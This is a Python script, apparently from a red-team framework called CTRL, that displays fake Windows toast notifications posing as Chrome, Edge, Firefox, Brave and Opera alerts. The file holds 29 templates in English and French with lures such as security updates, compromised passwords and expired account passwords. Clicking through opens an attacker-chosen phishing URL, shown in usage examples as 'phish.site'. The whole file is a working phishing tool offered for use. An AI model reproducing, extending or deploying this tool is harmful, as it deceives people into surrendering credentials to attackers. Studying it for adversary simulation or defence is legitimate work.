#!/usr/bin/env python3
"""
toast_notifier.py - Browser-spoofed toast notification phishing (CTRL toolkit)

Displays realistic Windows toast notifications mimicking browser alerts to phish credentials.
Supports 27 templates across Chrome, Edge, Firefox, Brave, Opera with bilingual support (EN/FR).

Part of the CTRL (Covert Tunnel and Remote Liaison) adversary simulation framework.

Usage:
    python3 toast_notifier.py --list
    python3 toast_notifier.py --template chrome_security_update --url "http://phish.site"
    python3 toast_notifier.py --template edge_password_expired --lang fr --url "http://phish.site"

Requirements:
    pip install win10toast

Author: AtF Framework
"""

import argparse
import sys
import time
import subprocess
from pathlib import Path
from typing import Optional, Dict, Any

try:
    from win10toast import ToastNotifier
    TOAST_AVAILABLE = True
except ImportError:
    TOAST_AVAILABLE = False
    print("[!] win10toast not available — install with: pip install win10toast", file=sys.stderr)


# ──────────────────────────────────────────────────────────────────
# Toast Notification Templates (Realistic scenarios by browser)
# ──────────────────────────────────────────────────────────────────

TOAST_TEMPLATES = {
    # ═══════════════════════════════════════════════════════════════
    # GOOGLE CHROME TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "chrome_security_update": {
        "lang": "en",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Chrome Security Update",
        "message": "A security update is available for Chrome. Click to install now.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    "chrome_password_compromised": {
        "lang": "en",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Password Alert",
        "message": "Chrome detected that one of your saved passwords may have been compromised. Review your passwords.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    "chrome_sync_problem": {
        "lang": "en",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Google Account Sync Issue",
        "message": "Chrome could not sync your data. Sign in again to resume syncing.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    "chrome_extension_blocked": {
        "lang": "en",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Extension Blocked",
        "message": "Chrome blocked an extension that may be harmful. Click to review extensions.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    # French Chrome templates
    "chrome_security_update_fr": {
        "lang": "fr",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Mise à jour de sécurité Chrome",
        "message": "Une mise à jour de sécurité est disponible pour Chrome. Cliquez pour installer maintenant.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    "chrome_password_compromised_fr": {
        "lang": "fr",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Alerte de mot de passe",
        "message": "Chrome a détecté qu'un de vos mots de passe enregistrés a peut-être été compromis. Vérifiez vos mots de passe.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    "chrome_sync_problem_fr": {
        "lang": "fr",
        "browser": "chrome",
        "browser_name": "Google Chrome",
        "title": "Problème de synchronisation du compte Google",
        "message": "Chrome n'a pas pu synchroniser vos données. Connectez-vous à nouveau pour reprendre la synchronisation.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    },
    
    # ═══════════════════════════════════════════════════════════════
    # MICROSOFT EDGE TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "edge_update_required": {
        "lang": "en",
        "browser": "edge",
        "browser_name": "Microsoft Edge",
        "title": "Edge Update Required",
        "message": "Microsoft Edge needs to install important security updates. Restart to complete the update.",
        "duration": 15,
        "icon_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    },
    
    "edge_password_expired": {
        "lang": "en",
        "browser": "edge",
        "browser_name": "Microsoft Edge",
        "title": "Microsoft Account",
        "message": "Your Microsoft account password has expired. Update your password to continue using Edge services.",
        "duration": 15,
        "icon_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    },
    
    "edge_smartscreen_alert": {
        "lang": "en",
        "browser": "edge",
        "browser_name": "Microsoft Edge",
        "title": "Microsoft Defender SmartScreen",
        "message": "SmartScreen detected a potentially unsafe download. Click to review security settings.",
        "duration": 15,
        "icon_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    },
    
    # French Edge templates
    "edge_update_required_fr": {
        "lang": "fr",
        "browser": "edge",
        "browser_name": "Microsoft Edge",
        "title": "Mise à jour Edge requise",
        "message": "Microsoft Edge doit installer des mises à jour de sécurité importantes. Redémarrez pour terminer la mise à jour.",
        "duration": 15,
        "icon_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    },
    
    "edge_password_expired_fr": {
        "lang": "fr",
        "browser": "edge",
        "browser_name": "Microsoft Edge",
        "title": "Compte Microsoft",
        "message": "Votre mot de passe de compte Microsoft a expiré. Mettez à jour votre mot de passe pour continuer à utiliser les services Edge.",
        "duration": 15,
        "icon_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    },
    
    "edge_smartscreen_alert_fr": {
        "lang": "fr",
        "browser": "edge",
        "browser_name": "Microsoft Edge",
        "title": "Microsoft Defender SmartScreen",
        "message": "SmartScreen a détecté un téléchargement potentiellement dangereux. Cliquez pour vérifier les paramètres de sécurité.",
        "duration": 15,
        "icon_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    },
    
    # ═══════════════════════════════════════════════════════════════
    # FIREFOX TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "firefox_update_available": {
        "lang": "en",
        "browser": "firefox",
        "browser_name": "Mozilla Firefox",
        "title": "Firefox Update Available",
        "message": "A new version of Firefox is available. Click to download and install.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    },
    
    "firefox_sync_problem": {
        "lang": "en",
        "browser": "firefox",
        "browser_name": "Mozilla Firefox",
        "title": "Firefox Sync Problem",
        "message": "Firefox Sync could not connect. Verify your Firefox account credentials.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    },
    
    "firefox_addon_problem": {
        "lang": "en",
        "browser": "firefox",
        "browser_name": "Mozilla Firefox",
        "title": "Add-on Requires Update",
        "message": "One or more of your add-ons needs to be updated for security. Click to update now.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    },
    
    # French Firefox templates
    "firefox_update_available_fr": {
        "lang": "fr",
        "browser": "firefox",
        "browser_name": "Mozilla Firefox",
        "title": "Mise à jour Firefox disponible",
        "message": "Une nouvelle version de Firefox est disponible. Cliquez pour télécharger et installer.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    },
    
    "firefox_sync_problem_fr": {
        "lang": "fr",
        "browser": "firefox",
        "browser_name": "Mozilla Firefox",
        "title": "Problème de synchronisation Firefox",
        "message": "Firefox Sync n'a pas pu se connecter. Vérifiez vos identifiants de compte Firefox.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    },
    
    "firefox_addon_problem_fr": {
        "lang": "fr",
        "browser": "firefox",
        "browser_name": "Mozilla Firefox",
        "title": "Module complémentaire nécessite une mise à jour",
        "message": "Un ou plusieurs de vos modules complémentaires doivent être mis à jour pour la sécurité. Cliquez pour mettre à jour maintenant.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Mozilla Firefox\firefox.exe",
    },
    
    # ═══════════════════════════════════════════════════════════════
    # BRAVE TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "brave_update_security": {
        "lang": "en",
        "browser": "brave",
        "browser_name": "Brave Browser",
        "title": "Brave Security Update",
        "message": "A critical security update is available for Brave. Install now to stay protected.",
        "duration": 15,
        "icon_path": r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
    },
    
    "brave_rewards_action": {
        "lang": "en",
        "browser": "brave",
        "browser_name": "Brave Browser",
        "title": "Brave Rewards",
        "message": "Action required for your Brave Rewards. Click to verify your account.",
        "duration": 12,
        "icon_path": r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
    },
    
    # French Brave templates
    "brave_update_security_fr": {
        "lang": "fr",
        "browser": "brave",
        "browser_name": "Brave Browser",
        "title": "Mise à jour de sécurité Brave",
        "message": "Une mise à jour de sécurité critique est disponible pour Brave. Installez maintenant pour rester protégé.",
        "duration": 15,
        "icon_path": r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
    },
    
    "brave_rewards_action_fr": {
        "lang": "fr",
        "browser": "brave",
        "browser_name": "Brave Browser",
        "title": "Brave Rewards",
        "message": "Action requise pour vos Brave Rewards. Cliquez pour vérifier votre compte.",
        "duration": 12,
        "icon_path": r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
    },
    
    # ═══════════════════════════════════════════════════════════════
    # OPERA TEMPLATES
    # ═══════════════════════════════════════════════════════════════
    
    "opera_vpn_expired": {
        "lang": "en",
        "browser": "opera",
        "browser_name": "Opera",
        "title": "Opera VPN",
        "message": "Your Opera VPN session has expired. Click to reconnect securely.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Opera\launcher.exe",
    },
    
    "opera_update_available": {
        "lang": "en",
        "browser": "opera",
        "browser_name": "Opera",
        "title": "Opera Update Available",
        "message": "A new version of Opera is ready to install. Click to update now.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Opera\launcher.exe",
    },
    
    # French Opera templates
    "opera_vpn_expired_fr": {
        "lang": "fr",
        "browser": "opera",
        "browser_name": "Opera",
        "title": "VPN Opera",
        "message": "Votre session VPN Opera a expiré. Cliquez pour vous reconnecter en toute sécurité.",
        "duration": 12,
        "icon_path": r"C:\Program Files\Opera\launcher.exe",
    },
    
    "opera_update_available_fr": {
        "lang": "fr",
        "browser": "opera",
        "browser_name": "Opera",
        "title": "Mise à jour Opera disponible",
        "message": "Une nouvelle version d'Opera est prête à être installée. Cliquez pour mettre à jour maintenant.",
        "duration": 15,
        "icon_path": r"C:\Program Files\Opera\launcher.exe",
    },
    
    # ═══════════════════════════════════════════════════════════════
    # UNIVERSAL TEMPLATES (work with any browser)
    # ═══════════════════════════════════════════════════════════════
    
    "generic_certificate_error": {
        "lang": "en",
        "browser": "generic",
        "browser_name": "Security Alert",
        "title": "Certificate Problem",
        "message": "Your security certificate has expired. Update your certificate to continue browsing securely.",
        "duration": 15,
        "icon_path": None,
    },
    
    "generic_certificate_error_fr": {
        "lang": "fr",
        "browser": "generic",
        "browser_name": "Alerte de sécurité",
        "title": "Problème de certificat",
        "message": "Votre certificat de sécurité a expiré. Mettez à jour votre certificat pour continuer à naviguer en toute sécurité.",
        "duration": 15,
        "icon_path": None,
    },
}


# ──────────────────────────────────────────────────────────────────
# ToastPhisher Class - Template-based notification generator
# ──────────────────────────────────────────────────────────────────

class ToastPhisher:
    """
    Generates and displays browser-spoofed toast notifications using templates.
    """
    
    def __init__(self, template: Dict[str, Any]):
        """
        Initialize toast phisher with a template.
        
        Args:
            template: Template dictionary containing title, message, icon, etc.
        """
        if not TOAST_AVAILABLE:
            raise RuntimeError("win10toast library not available")
        
        self.template = template
        self.notifier = ToastNotifier()
    
    def show_toast(self, url: Optional[str] = None) -> bool:
        """
        Display a toast notification using the loaded template.
        
        Args:
            url: Optional URL to open when clicked (overrides template default)
        
        Returns:
            True if notification was shown successfully
        """
        title = self.template["title"]
        message = self.template["message"]
        duration = self.template.get("duration", 10)
        icon_path = self.template.get("icon_path")
        
        # Use browser icon if available
        if icon_path and Path(icon_path).exists():
            icon = icon_path
        else:
            icon = None
        
        try:
            success = self.notifier.show_toast(
                title=title,
                msg=message,
                icon_path=icon,
                duration=duration,
                threaded=False
            )
            
            # If URL provided and user clicked, open it
            if url and success:
                time.sleep(1)  # Give user time to see notification
                self._open_url(url)
            
            return True
        except Exception as e:
            print(f"[!] Failed to show toast: {e}", file=sys.stderr)
            return False
    
    def _open_url(self, url: str):
        """Open URL using default browser or specified browser."""
        try:
            icon_path = self.template.get("icon_path")
            # Try to open with the spoofed browser if it exists
            if icon_path:
                browser_path = Path(icon_path)
                if browser_path.exists():
                    subprocess.Popen([str(browser_path), url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    return
            
            # Fallback to default browser
            subprocess.Popen(["cmd", "/c", "start", url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception as e:
            print(f"[!] Could not open URL: {e}", file=sys.stderr)


# ──────────────────────────────────────────────────────────────────
# Template listing and management
# ──────────────────────────────────────────────────────────────────

def list_templates():
    """List all available toast notification templates."""
    # Group templates by browser and language
    browsers = {
        "chrome": {"en": [], "fr": []},
        "edge": {"en": [], "fr": []},
        "firefox": {"en": [], "fr": []},
        "brave": {"en": [], "fr": []},
        "opera": {"en": [], "fr": []},
        "generic": {"en": [], "fr": []},
    }
    
    for key, template in TOAST_TEMPLATES.items():
        browser = template["browser"]
        lang = template["lang"]
        if browser in browsers:
            browsers[browser][lang].append((key, template))
    
    print("\n" + "=" * 80)
    print("AVAILABLE TOAST NOTIFICATION TEMPLATES")
    print("=" * 80 + "\n")
    
    for browser, langs in browsers.items():
        if not langs["en"] and not langs["fr"]:
            continue
        
        browser_display = {
            "chrome": "Google Chrome",
            "edge": "Microsoft Edge",
            "firefox": "Mozilla Firefox",
            "brave": "Brave Browser",
            "opera": "Opera",
            "generic": "Generic/Universal"
        }.get(browser, browser.title())
        
        print(f"🌐 {browser_display}")
        print("-" * 80)
        
        # English templates
        if langs["en"]:
            print("  English:")
            for key, tpl in langs["en"]:
                print(f"    {key:40} → {tpl['title']}")
        
        # French templates
        if langs["fr"]:
            print("  French:")
            for key, tpl in langs["fr"]:
                print(f"    {key:40} → {tpl['title']}")
        
        print()
    
    total = len(TOAST_TEMPLATES)
    en_count = len([t for t in TOAST_TEMPLATES.values() if t["lang"] == "en"])
    fr_count = len([t for t in TOAST_TEMPLATES.values() if t["lang"] == "fr"])
    
    print("=" * 80)
    print(f"Total: {total} templates ({en_count} EN, {fr_count} FR)")
    print("=" * 80 + "\n")


# ──────────────────────────────────────────────────────────────────
# Main CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="Browser-spoofed toast notification phishing tool with multi-templates (CTRL toolkit)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # List all templates
  %(prog)s --list
  
  # Chrome templates (English)
  %(prog)s --template chrome_security_update --url "http://phish.site/update"
  %(prog)s --template chrome_password_compromised --url "http://phish.site/passwords"
  %(prog)s --template chrome_sync_problem --url "http://phish.site/signin"
  
  # Chrome templates (French)
  %(prog)s --template chrome_security_update_fr --url "http://phish.site/update"
  %(prog)s --template chrome_password_compromised_fr --url "http://phish.site/passwords"
  
  # With language auto-selection
  %(prog)s --template chrome_security_update --lang fr --url "http://phish.site"
  
  # Edge templates
  %(prog)s --template edge_update_required --url "http://phish.site/edge-update"
  %(prog)s --template edge_password_expired_fr --url "http://phish.site/reset"
  
  # Firefox templates
  %(prog)s --template firefox_update_available --url "http://phish.site/firefox"
  %(prog)s --template firefox_sync_problem_fr --url "http://phish.site/sync"
  
  # Brave templates
  %(prog)s --template brave_update_security --url "http://phish.site/brave"
  %(prog)s --template brave_rewards_action --url "http://phish.site/rewards"
  
  # Opera templates
  %(prog)s --template opera_vpn_expired --url "http://phish.site/vpn"
  %(prog)s --template opera_update_available_fr --url "http://phish.site/opera"
  
  # Generic templates
  %(prog)s --template generic_certificate_error --url "http://phish.site/cert"
        """
    )
    
    parser.add_argument("--template", "-t",
                        help="Template to use (use --list to see all)")
    parser.add_argument("--lang", "-l", choices=["en", "fr"], default="en",
                        help="Language preference (default: en)")
    parser.add_argument("--url", "-u",
                        help="URL to open when user clicks notification")
    parser.add_argument("--list", action="store_true",
                        help="List all available templates")
    
    args = parser.parse_args()
    
    # Handle --list
    if args.list:
        list_templates()
        return 0
    
    # Require --template if not listing
    if not args.template:
        parser.error("--template is required (use --list to see available templates)")
    
    if not TOAST_AVAILABLE:
        print("[!] ERROR: win10toast library not installed", file=sys.stderr)
        print("[!] Install with: pip install win10toast", file=sys.stderr)
        return 1
    
    # Resolve template key (with language auto-selection)
    template_key = args.template
    
    # If template doesn't end with _fr/_en, try to add language suffix
    if not template_key.endswith("_fr") and not template_key.endswith("_en"):
        # Try adding language suffix
        candidate = f"{template_key}_{args.lang}"
        if candidate in TOAST_TEMPLATES:
            template_key = candidate
    
    # Get template
    if template_key not in TOAST_TEMPLATES:
        print(f"[!] ERROR: Template '{template_key}' not found", file=sys.stderr)
        print(f"[!] Use --list to see available templates", file=sys.stderr)
        return 1
    
    template = TOAST_TEMPLATES[template_key]
    
    # Create phisher
    try:
        phisher = ToastPhisher(template)
    except RuntimeError as e:
        print(f"[!] {e}", file=sys.stderr)
        return 1
    
    # Show toast
    print(f"[*] Showing toast notification:")
    print(f"    Browser: {template['browser_name']}")
    print(f"    Template: {template_key}")
    print(f"    Language: {template['lang'].upper()}")
    print(f"    Title: {template['title']}")
    print(f"    Message: {template['message'][:50]}...")
    
    success = phisher.show_toast(url=args.url)
    
    if success:
        print("[+] Toast notification displayed successfully")
        if args.url:
            print(f"[*] URL to open on click: {args.url}")
        return 0
    else:
        print("[!] Failed to display toast notification", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
